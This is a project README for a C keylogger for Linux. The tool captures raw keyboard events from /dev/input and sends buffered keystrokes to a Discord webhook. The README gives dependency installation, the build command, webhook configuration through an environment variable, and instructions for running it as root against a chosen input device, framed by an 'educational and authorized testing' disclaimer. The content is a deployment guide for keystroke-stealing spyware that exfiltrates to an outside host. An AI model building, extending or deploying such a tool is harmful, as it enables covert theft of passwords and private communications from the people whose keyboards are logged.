# KeyLogger-in-C
A keylogger built from C for Linux. It reads raw keyboard events from /dev/input and sends buffered keystrokes to a Discord webhook using libcurl and cJSON. Includes safe 64-byte buffering, auto-flush on Enter, backspace handling, cycling message limits, and env-based webhook config. Educational tool for low-level input and HTTP API work in pure C.
# Discord Webhook Key Logger

A keylogger built from C for Linux. It reads raw keyboard events from /dev/input and sends buffered keystrokes to a Discord webhook using libcurl and cJSON. Includes safe 64-byte buffering, auto-flush on Enter, backspace handling, cycling message limits, and env-based webhook config. Educational tool for low-level input and HTTP API work in pure C.

## Features

-   Raw Linux input event capture via `/dev/input/eventX`
-   Configurable US QWERTY keymap
-   Safe 64-byte message buffering with auto-flush
-   Backspace support within buffer
-   Cycling message counter (resets every 10 messages)
-   Webhook URL via environment variable
-   Minimal dependencies: libcurl, cJSON

## Requirements

-   Linux with `evdev` support
-   GCC or Clang
-   libcurl-dev, cjson-dev

```bash
# Debian/Ubuntu
sudo apt install libcurl4-openssl-dev libcjson-dev

# Arch
sudo pacman -S curl cjson

# Fedora
sudo dnf install libcurl-devel cjson-devel
```

## Building

```bash
gcc -o webhook_logger main.c -lcurl -lcjson -O2
```

## Configuration

```bash
export DISCORD_WEBHOOK_URL="https://discord.com/api/webhooks/YOUR_ID/YOUR_TOKEN"
```

> ⚠️ `sudo` strips env vars by default. Use:
> ```bash
> sudo DISCORD_WEBHOOK_URL="$DISCORD_WEBHOOK_URL" ./webhook_logger /dev/input/event0
> # or
> sudo -E ./webhook_logger /dev/input/event0
> ```

## Usage

```bash
sudo ./webhook_logger <input_device>
```

Find your device:
```bash
cat /proc/bus/input/devices
ls /dev/input/by-id/*keyboard*
```

## Customizing the Keymap

Edit `init_keymap()` in `main.c`. Add shift tracking for uppercase/symbols.

## License

Licensed under the [MIT License](LICENSE).

## Disclaimer

This software is provided for **educational and authorized testing purposes only**. Unauthorized keylogging is illegal in most jurisdictions. The authors assume no liability for misuse.
